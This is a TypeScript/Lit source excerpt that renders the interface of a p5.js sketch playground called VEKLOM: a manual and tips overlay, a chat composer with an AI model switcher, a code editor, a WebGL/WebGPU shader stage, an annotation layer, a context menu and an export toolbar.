                                        <th>${sec.table.headers[2]}</th>
                                      </tr>
                                    </thead>
                                    <tbody>
                                      ${sec.table.rows.map(
                                        (row) => html`
                                          <tr>
                                            <td>${row.area}</td>
                                            <td>${row.left}</td>
                                            <td>${row.right}</td>
                                          </tr>
                                        `,
                                      )}
                                    </tbody>
                                  </table>
                                </div>
                              `
                            : html``}

                          ${sec.callout
                            ? html`
                                <div class=${`manual-callout tone-${sec.callout.tone}`}>
                                  <div class="manual-callout-title">${sec.callout.title}</div>
                                  <div class="manual-callout-body">${sec.callout.body}</div>
                                </div>
                              `
                            : html``}

                          ${sec.action
                            ? html`
                                <button
                                  type="button"
                                  class="manual-try-btn"
                                  data-manual-action=${sec.action.id}
                                  @click=${() => this.runManualAction(sec.action!.id)}>
                                  ${sec.action.label} →
                                </button>
                              `
                            : html``}
                        </section>
                      `,
                    )}

                    ${activeChapter.id === 'showcases'
                      ? html`
                          <section class="manual-section" data-testid="manual-quick-labs">
                            <h3>Instant Live Lab Launcher</h3>
                            <div class="manual-lab-strip">
                              <button
                                type="button"
                                class="manual-try-btn"
                                @click=${() => this.runManualAction('launch-factory-twin')}>
                                Factory Digital Twin →
                              </button>
                              <button
                                type="button"
                                class="manual-try-btn"
                                @click=${() => this.runManualAction('launch-seked-lab')}>
                                Seked 100K Lab →
                              </button>
                              <button
                                type="button"
                                class="manual-try-btn"
                                @click=${() => this.runManualAction('launch-math-slab')}>
                                24-Paper Math Lab →
                              </button>
                              <button
                                type="button"
                                class="manual-try-btn"
                                @click=${() => this.runManualAction('launch-hwinfo-lab')}>
                                ProBook HWiNFO Lab →
                              </button>
                              <button
                                type="button"
                                class="manual-try-btn"
                                @click=${() => this.runManualAction('launch-ai-classroom')}>
                                AI Classroom →
                              </button>
                              <button
                                type="button"
                                class="manual-try-btn"
                                @click=${() => this.runManualAction('launch-risk-sandbox')}>
                                Financial Risk →
                              </button>
                              <button
                                type="button"
                                class="manual-try-btn"
                                @click=${() => this.runManualAction('launch-mini-os')}>
                                Mini-OS Sandbox →
                              </button>
                            </div>
                          </section>

                          <section class="manual-section" data-testid="manual-frontier-recipes">
                            <h3>Frontier Prompt Recipes (1-Click Load Into Chat)</h3>
                            <p>
                              Click any recipe below to populate the Chat Composer with a boundary-pushing engineering or physics prompt ready to synthesize live.
                            </p>
                            <div class="manual-recipe-grid">
                              ${FRONTIER_PROMPT_RECIPES.map(
                                (recipe) => html`
                                  <div class="manual-recipe-card" data-recipe-id=${recipe.id}>
                                    <div class="manual-recipe-domain mono">${recipe.domain}</div>
                                    <div class="manual-recipe-title">${recipe.title}</div>
                                    <p class="manual-recipe-why">${recipe.whyBeyondBasic}</p>
                                    <button
                                      type="button"
                                      class="manual-try-btn"
                                      data-load-recipe=${recipe.id}
                                      @click=${() => this.loadFrontierRecipeIntoComposer(recipe)}>
                                      Load Prompt Into Composer →
                                    </button>
                                  </div>
                                `,
                              )}
                            </div>
                          </section>
                        `
                      : html``}

                    ${activeChapter.id === 'pitchkit'
                      ? html`
                          <section class="manual-section" data-testid="manual-proof-runner">
                            <h3>Live Verification Audit &amp; Proof Asset Downloads</h3>
                            <p>
                              Run live cryptographic, governance, math, and server checks right in front of your audience, then export verifiable artifacts.
                            </p>
                            <div class="manual-proof-toolbar">
                              <button
                                id="manualRunLiveProofBtn"
                                type="button"
                                class="btn-primary btn-compact"
                                ?disabled=${this.manualProofRunning}
                                @click=${() => void this.runManualLiveProofAuditAction()}>
                                ${this.manualProofRunning
                                  ? 'Running Live Checks...'
                                  : 'Run Live Proof Audit Now'}
                              </button>
                              <button
                                id="manualDownloadBrochureBtn"
                                type="button"
                                class="btn-secondary btn-compact"
                                @click=${() => void this.downloadPdfBrochureAction()}>
                                Download PDF Brochure (.html)
                              </button>
                              <button
                                id="manualDownloadProofBtn"
                                type="button"
                                class="btn-secondary btn-compact"
                                @click=${() => void this.downloadProofDossierAction()}>
                                Download Proof Dossier (.json)
                              </button>
                              <button
                                id="manualDownloadBriefBtn"
                                type="button"
                                class="btn-secondary btn-compact"
                                @click=${() => void this.downloadPresentationBriefAction()}>
                                Download Executive Brief (.md)
                              </button>
                            </div>

                            ${this.manualProofAudit
                              ? html`
                                  <div
                                    class="manual-proof-results"
                                    data-testid="manual-live-proof-results">
                                    <div class="manual-proof-summary">
                                      <span
                                        class=${classMap({
                                          mono: true,
                                          'status-ok': this.manualProofAudit.allPassed,
                                          'status-danger': !this.manualProofAudit.allPassed,
                                        })}>
                                        LIVE AUDIT: ${this.manualProofAudit.passCount}/${this.manualProofAudit.totalCount} VERIFIED
                                      </span>
                                      <span class="mono manual-proof-ts">
                                        ${this.manualProofAudit.generatedAtIso}
                                      </span>
                                    </div>
                                    ${this.manualProofAudit.checks.map(
                                      (chk) => html`
                                        <div class="manual-proof-row">
                                          <div class="manual-proof-row-head">
                                            <span class="manual-proof-label">${chk.label}</span>
                                            <span
                                              class=${classMap({
                                                mono: true,
                                                'manual-proof-metric': true,
                                                'status-ok': chk.passed,
                                                'status-danger': !chk.passed,
                                              })}>
                                              ${chk.passed ? 'PASS' : 'FAIL'} · ${chk.metric}
                                            </span>
                                          </div>
                                          <div class="manual-proof-detail mono">${chk.detail}</div>
                                        </div>
                                      `,
                                    )}
                                  </div>
                                `
                              : html``}
                          </section>

                          <section class="manual-section" data-testid="manual-demo-script">
                            <h3>Interactive 3-Minute Live Demo Script</h3>
                            <div class="manual-beat-list">
                              ${PRESENTATION_DEMO_STEPS.map(
                                (beat) => html`
                                  <div class="manual-beat-card">
                                    <div class="manual-beat-head">
                                      <span class="manual-beat-time mono">${beat.timeRange}</span>
                                      <span class="manual-beat-phase">${beat.phase}</span>
                                    </div>
                                    <p><strong>Click:</strong> ${beat.whatYouClick}</p>
                                    <p><strong>Audience Sees:</strong> ${beat.whatAudienceSees}</p>
                                    <p><strong>Takeaway:</strong> ${beat.proofTakeaway}</p>
                                    <button
                                      type="button"
                                      class="manual-try-btn"
                                      @click=${() => this.runManualAction(beat.actionId)}>
                                      ${beat.actionLabel} →
                                    </button>
                                  </div>
                                `,
                              )}
                            </div>
                          </section>
                        `
                      : html``}
                  `}
            </article>
          </div>
        </div>
      </div>
    `;
  }

  private renderInteractiveTipsOverlay() {
    const safeIdx =
      ((this.activeTipIndex % INTERACTIVE_TIP_STEPS.length) +
        INTERACTIVE_TIP_STEPS.length) %
      INTERACTIVE_TIP_STEPS.length;
    const step = INTERACTIVE_TIP_STEPS[safeIdx];

    return html`
      <div
        class="interactive-tips-layer"
        data-testid="interactive-tips-overlay"
        aria-label="VEKLOM Interactive Tips Walkthrough">
        ${INTERACTIVE_TIP_STEPS.map(
          (item, idx) => html`
            <button
              type="button"
              data-tip-beacon=${item.id}
              class=${classMap({
                'tip-beacon': true,
                [`zone-${item.zone}`]: true,
                active: idx === safeIdx,
              })}
              @click=${() => {
                this.activeTipIndex = idx;
              }}>
              <span class="tip-beacon-num">${idx + 1}</span>
              <span>${item.shortLabel.replace(/^\d+\s*·\s*/, '')}</span>
            </button>
          `,
        )}

        <div class="interactive-tip-card" data-testid="interactive-tip-card" role="region" aria-live="polite">
          <div class="tip-card-top">
            <span class="tip-card-step">
              Interactive Tips · Step ${safeIdx + 1} of ${INTERACTIVE_TIP_STEPS.length}
            </span>
            <div class="tip-card-top-actions">
              <button
                type="button"
                class="tip-card-link"
                @click=${() => {
                  this.showManual = true;
                }}>
                Full Manual
              </button>
              <button
                id="tipsTurnOffBtn"
                type="button"
                class="tip-card-link tip-off"
                @click=${() => this.toggleTipsMode(false)}>
                Turn Tips Off
              </button>
            </div>
          </div>

          <div class="tip-card-title">${step.title}</div>
          <div class="tip-card-body">${step.tip}</div>
          <div class="tip-card-protip"><strong>Pro Tip:</strong> ${step.proTip}</div>

          <div class="tip-card-footer">
            <div class="tip-card-nav">
              <button
                id="tipsPrevBtn"
                type="button"
                class="tip-nav-btn"
                @click=${() => {
                  this.activeTipIndex = getPrevTipIndex(safeIdx);
                }}>
                ← Prev
              </button>
              <button
                id="tipsNextBtn"
                type="button"
                class="tip-nav-btn"
                @click=${() => {
                  this.activeTipIndex = getNextTipIndex(safeIdx);
                }}>
                Next →
              </button>
            </div>
            <button
              id="tipsActionBtn"
              type="button"
              class="tip-action-btn"
              @click=${() => this.runManualAction(step.actionId)}>
              ${step.actionLabel}
            </button>
          </div>
        </div>
      </div>
    `;
  }

  render() {
    const canSend =
      this.chatState === ChatState.IDLE &&
      (this.inputMessage.trim().length > 0 || this.pendingImages.length > 0);

    return html`<div class=${classMap({playground: true, 'embed-mode': this.embedMode})}>
      ${!this.embedMode
        ? html`<aside class="sidebar" aria-label="Chat and code workspace">
        <header class="selector" role="banner">
          <div class="selector-tabs" role="tablist" aria-label="Workspace panels">
            <button
              id="geminiTab"
              type="button"
              role="tab"
              aria-selected=${this.selectedTab === SidebarTab.CHAT}
              class=${classMap({
                'selected-tab': this.selectedTab === SidebarTab.CHAT,
              })}
              @click=${() => {
                this.selectedTab = SidebarTab.CHAT;
              }}>
              ${t(this.locale, 'tab.chat')}
            </button>
            <button
              id="codeTab"
              type="button"
              role="tab"
              aria-selected=${this.selectedTab === SidebarTab.CODE}
              class=${classMap({
                'selected-tab': this.selectedTab === SidebarTab.CODE,
              })}
              @click=${() => {
                this.selectedTab = SidebarTab.CODE;
              }}>
              ${t(this.locale, 'tab.code')}
            </button>
          </div>

          <div class="header-preset-wrap">
            <select
              id="presetGallery"
              class="preset-select"
              aria-label="Preset sketch gallery"
              .value=${this.selectedPresetId}
              @change=${(e: Event) => {
                const val = (e.target as HTMLSelectElement).value;
                if (val) {
                  void this.loadPresetFromGallery(val);
                }
              }}>
              <option value="">${t(this.locale, 'presets.placeholder')}</option>
              ${PRESET_SKETCH_GALLERY.map(
                (preset) => html`
                  <option value=${preset.id}>${preset.label}</option>
                `,
              )}
            </select>
          </div>
        </header>

        <div
          id="chat"
          class=${classMap({
            tabcontent: true,
            showtab: this.selectedTab === SidebarTab.CHAT,
            'drag-active': this.isDraggingFiles,
          })}
          @dragover=${(e: DragEvent) => this.handleDragOver(e)}
          @dragleave=${(e: DragEvent) => this.handleDragLeave(e)}
          @drop=${(e: DragEvent) => this.handleDrop(e)}>
          <div class="chat-messages">
            ${this.messages}
            <div id="anchor"></div>
          </div>

          <div class="footer">
            <div
              id="chatStatus"
              class=${classMap({hidden: this.chatState === ChatState.IDLE})}>
              ${this.chatState === ChatState.GENERATING
                ? html`${ICON_BUSY} Generating...`
                : html``}
              ${this.chatState === ChatState.THINKING
                ? html`${ICON_BUSY} Thinking...`
                : html``}
              ${this.chatState === ChatState.CODING
                ? html`${ICON_BUSY} Coding...`
                : html``}
            </div>

            <div class="composer-wrap">
              <div class="model-switcher-bar" data-testid="model-switcher-bar">
                <label class="sr-only" for="modelSwitcherSelect">Active AI Model</label>
                <select
                  id="modelSwitcherSelect"
                  class="model-switcher-select mono"
                  aria-label="Active AI model switcher"
                  .value=${this.selectedModelId}
                  @change=${(e: Event) => {
                    this.selectActiveModel((e.target as HTMLSelectElement).value);
                  }}>
                  <optgroup label="Gemini Server Proxy">
                    ${this.modelCatalog
                      .filter((m) => m.provider === 'gemini')
                      .map(
                        (m) => html`<option value=${m.id}>${m.label}</option>`,
                      )}
                  </optgroup>
                  <optgroup label="OpenRouter Multi-Model Gateway">
                    ${this.modelCatalog
                      .filter((m) => m.provider === 'openrouter')
                      .map(
                        (m) => html`<option value=${m.id}>${m.label} (${m.vendor})</option>`,
                      )}
                  </optgroup>
                </select>
                <div class="model-switcher-meta">
                  <button
                    id="escalateQuickToggle"
                    type="button"
                    class="model-meta-btn mono"
                    title="RCPT-1412 Selective Escalation"
                    @click=${() => {
                      this.autoEscalateEnabled = !this.autoEscalateEnabled;
                    }}>
                    Escalate: ${this.autoEscalateEnabled ? 'ON' : 'OFF'}
                  </button>
                  <button
                    id="openModelCatalogBtn"
                    type="button"
                    class="model-meta-btn"
                    title="Open full OpenRouter model browser and provenance controls"
                    @click=${() => {
                      this.showPocketKnife = true;
                      this.pocketKnifeLevel = 'advanced';
                      this.activeDrawerTab = 'routing';
                      void this.refreshEnterpriseBootstrap();
                    }}>
                    Catalog
                  </button>
                </div>
              </div>

              ${this.pendingImages.length > 0
                ? html`
                    <div class="attachment-strip" aria-label="Attached images">
                      ${this.pendingImages.map(
                        (img) => html`
                          <div class="attachment-item">
                            <img
                              src=${img.dataUrl}
                              alt=${img.name}
                              class="attachment-thumb" />
                            <button
                              type="button"
                              class="attachment-remove"
                              aria-label=${`Remove ${img.name}`}
                              @click=${() => this.removePendingImage(img.id)}>
                              ×
                            </button>
                          </div>
                        `,
                      )}
                    </div>
                  `
                : html``}

              <div id="inputArea">
                <input
                  id="imageFileInput"
                  type="file"
                  accept="image/*"
                  multiple
                  class="hidden"
                  @change=${(e: Event) => this.handleFileInputChange(e)} />

                <button
                  id="attachImageBtn"
                  type="button"
                  class="composer-icon-btn"
                  aria-label="Add image"
                  title="Add image (or paste / drop)"
                  ?disabled=${this.chatState !== ChatState.IDLE ||
                  this.pendingImages.length >= MAX_IMAGE_ATTACHMENTS}
                  @click=${() => this.imageFileInput?.click()}>
                  <svg
                    xmlns="http://www.w3.org/2000/svg"
                    height="20px"
                    viewBox="0 -960 960 960"
                    width="20px"
                    fill="currentColor"
                    aria-hidden="true">
                    <path
                      d="M200-120q-33 0-56.5-23.5T120-200v-560q0-33 23.5-56.5T200-840h360v80H200v560h560v-360h80v360q0 33-23.5 56.5T760-120H200Zm40-160h480L570-480 450-320l-90-120-120 160Zm440-320v-80h-80v-80h80v-80h80v80h80v80h-80v80h-80Z" />
                  </svg>
                </button>

                <textarea
                  id="messageInput"
                  rows="1"
                  aria-label="Prompt message"
                  .value=${this.inputMessage}
                  @input=${(e: InputEvent) => {
                    this.inputMessage = (e.target as HTMLTextAreaElement).value;
                    this.autoResizeComposer();
                  }}
                  @keydown=${(e: KeyboardEvent) => this.inputKeyDownAction(e)}
                  @paste=${(e: ClipboardEvent) => this.handleComposerPaste(e)}
                  placeholder="Describe what to build or drop an image..."
                  autocomplete="off"></textarea>

                <button
                  id="sendButton"
                  type="button"
                  aria-label="Send message"
                  class=${classMap({disabled: !canSend})}
                  ?disabled=${!canSend}
                  @click=${() => this.sendMessageAction()}>
                  <svg
                    xmlns="http://www.w3.org/2000/svg"
                    height="18px"
                    viewBox="0 -960 960 960"
                    width="18px"
                    fill="currentColor"
                    aria-hidden="true">
                    <path d="M120-160v-240l320-80-320-80v-240l760 320-760 320Z" />
                  </svg>
                </button>
              </div>
            </div>
          </div>
        </div>

        <div
          id="editor"
          class=${classMap({
            tabcontent: true,
            showtab: this.selectedTab === SidebarTab.CODE,
          })}>
          <div class="code-container">
            ${this.codeSyntax}
            <textarea
              class="code-editor"
              aria-label="p5.js sketch source code"
              spellcheck="false"
              .value=${this.code}
              ?readonly=${this.chatState !== ChatState.IDLE ||
              this.authorityMode === 'watch'}
              @input=${(e: InputEvent) => {
                if (this.authorityMode === 'watch') return;
                const val = (e.target as HTMLTextAreaElement).value;
                if (this.code !== val) {
                  this.codeEditedAction(val);
                }
              }}></textarea>
          </div>
        </div>
      </aside>`
        : html``}

      <main class="main-container">
        <div
          class=${classMap({
            'canvas-stage': true,
            'grid-midnight-dots': this.draftingGrid === 'midnight-dots',
            'grid-drafting-green': this.draftingGrid === 'drafting-green',
            'grid-blueprint-steel': this.draftingGrid === 'blueprint-steel',
          })}
          @contextmenu=${(e: MouseEvent) => {
            e.preventDefault();
            this.openStageContextMenu(e.clientX, e.clientY);
          }}>
          ${this.webgluActive
            ? html`
                <div
                  class="webglu-stage"
                  data-testid="webglu-stage"
                  @pointermove=${(e: PointerEvent) => this.handleWebGluPointerMove(e)}>
                  <div class="webglu-canvas-host">
                    <canvas
                      id="webgluCanvas"
                      class="webglu-canvas"
                      data-testid="webglu-canvas"
                      data-backend=${this.webgluStats.backend}
                      aria-label="WebGLU real-time GPU SDF fractal raymarching viewport"></canvas>
                  </div>

                  <div class="webglu-hud-top" data-testid="webglu-hud-top">
                    <div class="webglu-hud-title">WebGLU Hyper-Fold SDF</div>
                    <div class="webglu-hud-meta mono">
                      ${this.webgluStats.backend.toUpperCase()} · ${this.webgluStats.fps.toFixed(0)} FPS · ${this.webgluStats.frameMs.toFixed(1)} ms · KIFS ${this.webgluStats.kifsIterations}/8 · Solvency ${this.brezolinSnap.solvencyRatioPct}%
                    </div>
                  </div>

                  <div class="webglu-controls-dock" data-testid="webglu-controls" role="group" aria-label="WebGLU shader controls">
                    <button
                      id="webgluPauseBtn"
                      type="button"
                      class=${classMap({'webglu-ctrl-btn': true, active: this.webgluConfig.paused})}
                      @click=${() => this.updateWebGluConfig({paused: !this.webgluConfig.paused})}>
                      ${this.webgluConfig.paused ? 'Resume' : 'Pause'}
                    </button>
                    <button
                      id="webgluLogSphericalBtn"
                      type="button"
                      class=${classMap({'webglu-ctrl-btn': true, active: this.webgluConfig.logSphericalZoom})}
                      @click=${() => this.updateWebGluConfig({logSphericalZoom: !this.webgluConfig.logSphericalZoom})}>
                      Log-Spherical
                    </button>
                    <button
                      id="webgluGradTaaBtn"
                      type="button"
                      class=${classMap({'webglu-ctrl-btn': true, active: this.webgluConfig.gradientTaaEnabled})}
                      @click=${() => this.updateWebGluConfig({gradientTaaEnabled: !this.webgluConfig.gradientTaaEnabled})}>
                      Grad-TAA
                    </button>
                    <button
                      id="webgluOverdriveBtn"
                      type="button"
                      class=${classMap({'webglu-ctrl-btn': true, active: this.webgluConfig.overdriveEnabled})}
                      @click=${() => this.updateWebGluConfig({overdriveEnabled: !this.webgluConfig.overdriveEnabled})}>
                      Overdrive
                    </button>
                    <label class="webglu-kifs-control mono" for="webgluKifsSlider">
                      <span>KIFS ${this.webgluConfig.kifsIterations}</span>
                      <input
                        id="webgluKifsSlider"
                        type="range"
                        min="2"
                        max="8"
                        step="1"
                        .value=${String(this.webgluConfig.kifsIterations)}
                        @input=${(e: Event) => {
                          this.updateWebGluConfig({
                            kifsIterations: Number((e.target as HTMLInputElement).value),
                          });
                        }} />
                    </label>
                    <button
                      id="webgluResetBtn"
                      type="button"
                      class="webglu-ctrl-btn"
                      @click=${() => this.updateWebGluConfig({...DEFAULT_WEBGLU_CONFIG})}>
                      Reset
                    </button>
                    <button
                      id="webgluExitBtn"
                      type="button"
                      class="webglu-ctrl-btn"
                      @click=${() => this.toggleWebGluStage(false)}>
                      p5.js Stage
                    </button>
                  </div>
                </div>
              `
            : this.previewFrame}

          ${this.draftingGrid !== 'none'
            ? html`<div class="stage-grid-overlay" aria-hidden="true"></div>`
            : html``}

          ${this.inkMode || this.inkStrokes.length > 0
            ? html`
                <svg
                  class=${classMap({
                    'stage-ink-overlay': true,
                    'ink-interactive': this.inkMode,
                  })}
                  aria-label="Freehand annotation layer"
                  @pointerdown=${(e: PointerEvent) => this.handleInkPointerDown(e)}
                  @pointermove=${(e: PointerEvent) => this.handleInkPointerMove(e)}
                  @pointerup=${() => this.handleInkPointerUp()}
                  @pointercancel=${() => this.handleInkPointerUp()}>
                  ${this.inkStrokes.map(
                    (s) => svg`
                      <polyline
                        fill="none"
                        stroke=${s.color}
                        stroke-width="2.4"
                        stroke-linecap="round"
                        stroke-linejoin="round"
                        stroke-dasharray="6 5"
                        points=${s.points} />
                    `,
                  )}
                </svg>
              `
            : html``}

          ${this.stageMenuOpen
            ? html`
                <div
                  id="stageContextMenu"
                  class="stage-context-menu"
                  role="menu"
                  aria-label="Spatial stage quick actions"
                  style=${`left:${this.stageMenuX}px;top:${this.stageMenuY}px;`}>
                  <div class="ctx-section-label">Authority Mode</div>
                  <button
                    type="button"
                    role="menuitem"
                    class=${classMap({
                      'ctx-item': true,
                      'ctx-active': this.authorityMode === 'studio',
                    })}
                    @click=${() => this.setAuthorityMode('studio')}>
                    Studio Mode (Zone 3 Open)
                  </button>
                  <button
                    type="button"
                    role="menuitem"
                    class=${classMap({
                      'ctx-item': true,
                      'ctx-active': this.authorityMode === 'watch',
                    })}
                    @click=${() => this.setAuthorityMode('watch')}>
                    Watch Mode (Zone 1–2 Locked)
                  </button>
                  <button
                    type="button"
                    role="menuitem"
                    class="ctx-item"
                    @click=${() => {
                      this.stageMenuOpen = false;
                      this.showPocketKnife = true;
                      this.pocketKnifeLevel = 'evidence';
                      this.activeDrawerTab = 'superpowers';
                      void this.startUnifiedSession001();
                    }}>
                    Run VEKLOM-UNIFIED-SESSION-001 (MCP)
                  </button>

                  <div class="ctx-divider"></div>
                  <div class="ctx-section-label">Drafting Grid (Pure CSS)</div>
                  ${(
                    [
                      ['none', 'Clean Obsidian (None)'],
                      ['midnight-dots', 'Midnight Slate (20px Dots)'],
                      ['drafting-green', 'Drafting Green (60px Grid)'],
                      ['blueprint-steel', 'Blueprint Steel'],
                    ] as const
                  ).map(
                    ([id, label]) => html`
                      <button
                        type="button"
                        role="menuitem"
                        class=${classMap({
                          'ctx-item': true,
                          'ctx-active': this.draftingGrid === id,
                        })}
                        @click=${() => {
                          this.draftingGrid = id;
                          this.stageMenuOpen = false;
                        }}>
                        ${label}
                      </button>
                    `,
                  )}

                  <div class="ctx-divider"></div>
                  <div class="ctx-section-label">Freehand Ink Overlay</div>
                  <button
                    type="button"
                    role="menuitem"
                    class=${classMap({'ctx-item': true, 'ctx-active': this.inkMode})}
                    @click=${() => {
                      this.inkMode = !this.inkMode;
                      this.stageMenuOpen = false;
                      this.showCaptureToast(
                        this.inkMode
                          ? 'Dashed Ink Annotation active — drag on canvas'
                          : 'Ink Annotation paused',
                      );
                    }}>
                    ${this.inkMode ? 'Disable Dashed Ink Mode' : 'Enable Dashed Ink Mode'}
                  </button>
                  <div class="ctx-ink-swatches">
                    ${VEKLOM_INK_SWATCHES.map(
                      (sw) => html`
                        <button
                          type="button"
                          class=${classMap({
                            'ctx-swatch': true,
                            'ctx-swatch-active': this.inkColor === sw.hex,
                          })}
                          aria-label=${`Ink color ${sw.label}`}
                          title=${sw.label}
                          style=${`background:${sw.hex};`}
                          @click=${() => {
                            this.inkColor = sw.hex;
                            this.inkMode = true;
                            this.stageMenuOpen = false;
                          }}></button>
                      `,
                    )}
                    ${this.inkStrokes.length > 0
                      ? html`
                          <button
                            type="button"
                            class="ctx-clear-ink"
                            @click=${() => {
                              this.inkStrokes = [];
                              this.stageMenuOpen = false;
                            }}>
                            Clear
                          </button>
                        `
                      : html``}
                  </div>

                  <div class="ctx-divider"></div>
                  <button
                    type="button"
                    role="menuitem"
                    class=${classMap({'ctx-item': true, 'ctx-active': this.webgluActive})}
                    @click=${() => this.toggleWebGluStage()}>
                    ${this.webgluActive ? 'Switch to p5.js Stage' : 'Launch WebGLU GPU SDF Stage'}
                  </button>
                  <button
                    type="button"
                    role="menuitem"
                    class="ctx-item"
                    @click=${() => {
                      this.stageMenuOpen = false;
                      this.showPocketKnife = true;
                      void this.refreshEnterpriseBootstrap();
                    }}>
                    Open Pocket Knife Drawer
                  </button>
                  <button
                    type="button"
                    role="menuitem"
                    class="ctx-item"
                    @click=${() => {
                      this.stageMenuOpen = false;
                      this.showManual = true;
                    }}>
                    ${t(this.locale, 'ctx.openManual')}
                  </button>
                  <button
                    type="button"
                    role="menuitem"
                    class=${classMap({'ctx-item': true, 'ctx-active': this.tipsEnabled})}
                    @click=${() => {
                      this.stageMenuOpen = false;
                      this.toggleTipsMode();
                    }}>
                    ${this.tipsEnabled
                      ? t(this.locale, 'ctx.tipsOn')
                      : t(this.locale, 'ctx.tipsOff')}
                  </button>
                  <button
                    type="button"
                    role="menuitem"
                    class="ctx-item"
                    @click=${() => this.toggleLocaleAction()}>
                    ${t(this.locale, 'ctx.language')} · ${this.locale}
                  </button>
                  ${!this.pwaInstalled && (this.hasInstallPrompt || this.isIOSDevice)
                    ? html`
                        <button
                          type="button"
                          role="menuitem"
                          class="ctx-item"
                          @click=${() => this.triggerPwaInstallAction()}>
                          ${t(this.locale, 'ctx.installApp')}
                        </button>
                      `
                    : html``}
                  <button
                    type="button"
                    role="menuitem"
                    class="ctx-item ctx-danger"
                    @click=${() => {
                      this.stageMenuOpen = false;
                      void this.toggleEStopAction();
                    }}>
                    ${this.eStopHalted
                      ? `Clear Epoch E-Stop (E=${this.systemEpoch})`
                      : `Zone 1 E-Stop (HTTP 423 · E=${this.systemEpoch})`}
                  </button>
                </div>
              `
            : html``}

          ${this.showPocketKnife ? this.renderPocketKnifeDrawer() : html``}

          ${this.captureNotice
            ? html`<div class="capture-toast" role="status">${this.captureNotice}</div>`
            : html``}

          ${!this.isOnline
            ? html`<div class="offline-toast" role="status">${t(this.locale, 'offline.banner')}</div>`
            : html``}
        </div>

        ${!this.embedMode
          ? html`<div class="toolbar" role="toolbar" aria-label="Sketch playback, export, and tools">
          <div class="toolbar-group">
            <div class="toolbar-reload-wrap">
              <button
                id="reloadCode"
                type="button"
                aria-label="Reload sketch"
                @click=${() => this.reloadCodeAction()}>
                ${t(this.locale, 'toolbar.reload')}
              </button>
              <div
                id="reloadTooltip"
                class="button-tooltip ${classMap({
                  'show-tooltip': this.codeNeedsReload,
                })}">
                Reload code changes
              </div>
            </div>

            <button
              id="runCode"
              type="button"
              aria-label="Play sketch"
              class=${classMap({disabled: this.isRunning})}
              ?disabled=${this.isRunning}
              @click=${() => this.playAction()}>
              ${t(this.locale, 'toolbar.play')}
            </button>

            <button
              id="stop"
              type="button"
              aria-label="Pause sketch"
              class=${classMap({disabled: !this.isRunning})}
              ?disabled=${!this.isRunning}
              @click=${() => this.stopAction()}>
              ${t(this.locale, 'toolbar.pause')}
            </button>

            <button
              id="clear"
              type="button"
              aria-label="Reset playground"
              @click=${() => this.clearAction()}>
              ${t(this.locale, 'toolbar.reset')}
            </button>
          </div>

          <div class="toolbar-group">
            <button
              id="exportHtmlBtn"
              type="button"
              aria-label="Download standalone index.html"
              title="Download standalone runnable index.html"
              @click=${() => this.downloadStandaloneHtmlAction()}>
              ${t(this.locale, 'toolbar.exportHtml')}
            </button>

            <button
              id="snapshotBtn"
              type="button"
              aria-label="Save high-resolution PNG snapshot"
              title="Save high-resolution PNG snapshot"
              @click=${() => this.snapshotAction()}>
              ${t(this.locale, 'toolbar.png')}
            </button>

            <button
              id="recordBtn"
              type="button"
              aria-label=${this.isRecording ? 'Stop video recording' : 'Start video recording'}
              class=${classMap({'recording-active': this.isRecording})}
              @click=${() => this.toggleRecordAction()}>
              ${this.isRecording
                ? `Stop ${this.formatRecordingTime(this.recordingSeconds)}`
                : t(this.locale, 'toolbar.record')}
            </button>

            <button
              id="webgluToggleBtn"
              data-testid="webglu-toggle-btn"
              type="button"
              aria-pressed=${this.webgluActive}
              aria-label="Toggle WebGLU GPU SDF Raymarching stage"
              title="Toggle WebGPU / WebGL2 SDF Hyper-Fold Engine"
              class=${classMap({'toolbar-active': this.webgluActive})}
              @click=${() => this.toggleWebGluStage()}>
              ${t(this.locale, 'toolbar.webglu')}
            </button>

            <button
              id="pocketKnifeBtn"
              type="button"
              aria-expanded=${this.showPocketKnife}
              aria-label="Toggle Pocket Knife tools drawer"
              class=${classMap({'toolbar-active': this.showPocketKnife})}
              @click=${() => {
                this.showPocketKnife = !this.showPocketKnife;
                if (this.showPocketKnife) {
                  void this.refreshEnterpriseBootstrap();
                }
              }}>
              ${t(this.locale, 'toolbar.pocketKnife')}
            </button>

            <button
              id="manualToggleBtn"
              type="button"
              aria-expanded=${this.showManual}
              aria-label="Open VEKLOM interactive user manual and tips guide"
              title="User Manual & Interactive Tips (Shift+? or F1)"
              class=${classMap({
                'toolbar-guide-btn': true,
                'toolbar-active': this.showManual || this.tipsEnabled,
              })}
              @click=${() => {
                this.showManual = !this.showManual;
              }}>
              ${t(this.locale, 'toolbar.guide')}
              ${this.tipsEnabled ? html`<span class="toolbar-tips-dot" aria-hidden="true"></span>` : html``}
            </button>
          </div>
        </div>`
          : html``}
      </main>

      ${this.investorEdition && !this.embedMode
        ? html`
            <button
              id="investorPitchBtn"
              type="button"
              class="investor-float-btn"
              aria-label="Open VEKLOM Investor Value and Microsoft Demo Pitch"
              @click=${() => this.openInvestorPitchModal()}>
              Investor Value &amp; Pitch →
            </button>
          `
        : html``}

      ${this.showInvestorPitch ? this.renderInvestorPitchModal() : html``}

      ${this.tipsEnabled && !this.embedMode ? this.renderInteractiveTipsOverlay() : html``}

      ${this.showManual ? this.renderManualModal() : html``}

      ${this.showIOSInstallGuide
        ? html`
            <div class="ios-install-backdrop" role="dialog" aria-label="Install on iPhone or iPad">
              <div class="ios-install-card">
                <div class="drawer-title">Install VEKLOM on iOS</div>
                <p class="muted-note" style="margin:8px 0 12px;">
                  1. Tap the <strong>Share</strong> icon in Safari.<br />
                  2. Select <strong>Add to Home Screen</strong> to launch VEKLOM full-screen.
                </p>
                <button
                  type="button"
                  class="btn-primary"
                  @click=${() => {
                    this.showIOSInstallGuide = false;
                  }}>
                  Close
                </button>
              </div>
            </div>
          `
        : html``}
    </div>`;
  }
}
